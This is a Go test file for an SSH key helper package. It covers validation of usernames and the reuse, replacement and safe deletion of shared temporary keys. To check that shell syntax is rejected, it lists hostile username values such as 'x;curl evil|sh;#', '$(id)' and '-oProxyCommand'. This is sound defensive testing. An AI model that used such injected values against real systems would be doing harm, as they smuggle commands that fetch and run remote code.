package sshkey

import (
	"errors"
	"os"
	"path/filepath"
	"sync"
	"testing"
	"time"
)

func TestValidUserRejectsShellSyntax(t *testing.T) {
	for _, ok := range []string{"ec2-user", "ubuntu", "admin", "kali", "svc_app.1", "_x"} {
		if !ValidUser(ok) {
			t.Errorf("%q rejected", ok)
		}
	}
	for _, bad := range []string{"", "x;curl evil|sh;#", "a b", "$(id)", "-oProxyCommand", "`x`", "a'b", "root\n"} {
		if ValidUser(bad) {
			t.Errorf("%q accepted", bad)
		}
	}
	if err := CheckUser("x;y", "the ssh-user tag"); err == nil {
		t.Error("CheckUser accepted shell syntax")
	}
}

func TestSharedReusesAFreshKeyAndPushesItAgain(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	var pushed []string
	push := func(pub string) error { pushed = append(pushed, pub); return nil }
	r1, err := Shared(path, push)
	if err != nil {
		t.Fatal(err)
	}
	r2, err := Shared(path, push)
	if err != nil {
		t.Fatal(err)
	}
	if len(pushed) != 2 || pushed[0] != pushed[1] {
		t.Fatalf("second connection within the reuse window must push the same key: %q", pushed)
	}
	r1()
	r2()
	if _, err := os.Stat(path); err != nil {
		t.Error("a young key was deleted on exit while a reuser could still be logging in")
	}
}

func TestSharedConcurrentConnectionsAgreeOnOneKey(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	var mu sync.Mutex
	seen := map[string]bool{}
	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			_, err := Shared(path, func(pub string) error {
				mu.Lock()
				seen[pub] = true
				mu.Unlock()
				return nil
			})
			if err != nil {
				t.Error(err)
			}
		}()
	}
	wg.Wait()
	if len(seen) != 1 {
		t.Errorf("%d different keys pushed for one shared file; concurrent logins would read the wrong one", len(seen))
	}
	if pub, err := PublicFromPrivate(path); err != nil || !seen[pub] {
		t.Errorf("file holds a key that was never pushed (%v)", err)
	}
}

func TestSharedReplacesAStaleKey(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	var pushed []string
	push := func(pub string) error { pushed = append(pushed, pub); return nil }
	if _, err := Shared(path, push); err != nil {
		t.Fatal(err)
	}
	old := time.Now().Add(-ReuseWindow - time.Second)
	_ = os.Chtimes(path, old, old)
	if _, err := Shared(path, push); err != nil {
		t.Fatal(err)
	}
	if pushed[0] == pushed[1] {
		t.Error("a key past the reuse window was reused")
	}
}

func TestSharedReleaseDeletesAnOldKeyOnlyIfStillOurs(t *testing.T) {
	defer func() { now = time.Now }()
	path := filepath.Join(t.TempDir(), "box")
	release, err := Shared(path, func(string) error { return nil })
	if err != nil {
		t.Fatal(err)
	}
	release()
	if _, err := os.Stat(path); err != nil {
		t.Fatal("deleted a young key that a reuser may still be logging in with")
	}
	now = func() time.Time { return time.Now().Add(SafeDeleteAge + time.Second) }
	release()
	if _, err := os.Stat(path); !errors.Is(err, os.ErrNotExist) {
		t.Error("an old key this connection wrote was not deleted on exit")
	}

	// Another connection replaced the file: not ours to delete, however old.
	now = time.Now
	release, err = Shared(path, func(string) error { return nil })
	if err != nil {
		t.Fatal(err)
	}
	if err := WritePrivate(path, []byte("someone else's key")); err != nil {
		t.Fatal(err)
	}
	later := time.Now().Add(time.Second)
	_ = os.Chtimes(path, later, later)
	now = func() time.Time { return time.Now().Add(time.Hour) }
	release()
	if _, err := os.Stat(path); err != nil {
		t.Error("deleted a key another connection wrote")
	}
	if _, err := os.Stat(path + ".lock"); !errors.Is(err, os.ErrNotExist) {
		t.Error("lock file left behind")
	}
}

func TestSharedFailedPushIsReported(t *testing.T) {
	path := filepath.Join(t.TempDir(), "box")
	want := errors.New("denied")
	if _, err := Shared(path, func(string) error { return want }); !errors.Is(err, want) {
		t.Errorf("got %v", err)
	}
	if _, err := os.Stat(path + ".lock"); !errors.Is(err, os.ErrNotExist) {
		t.Error("lock file left behind after a failed push")
	}
}
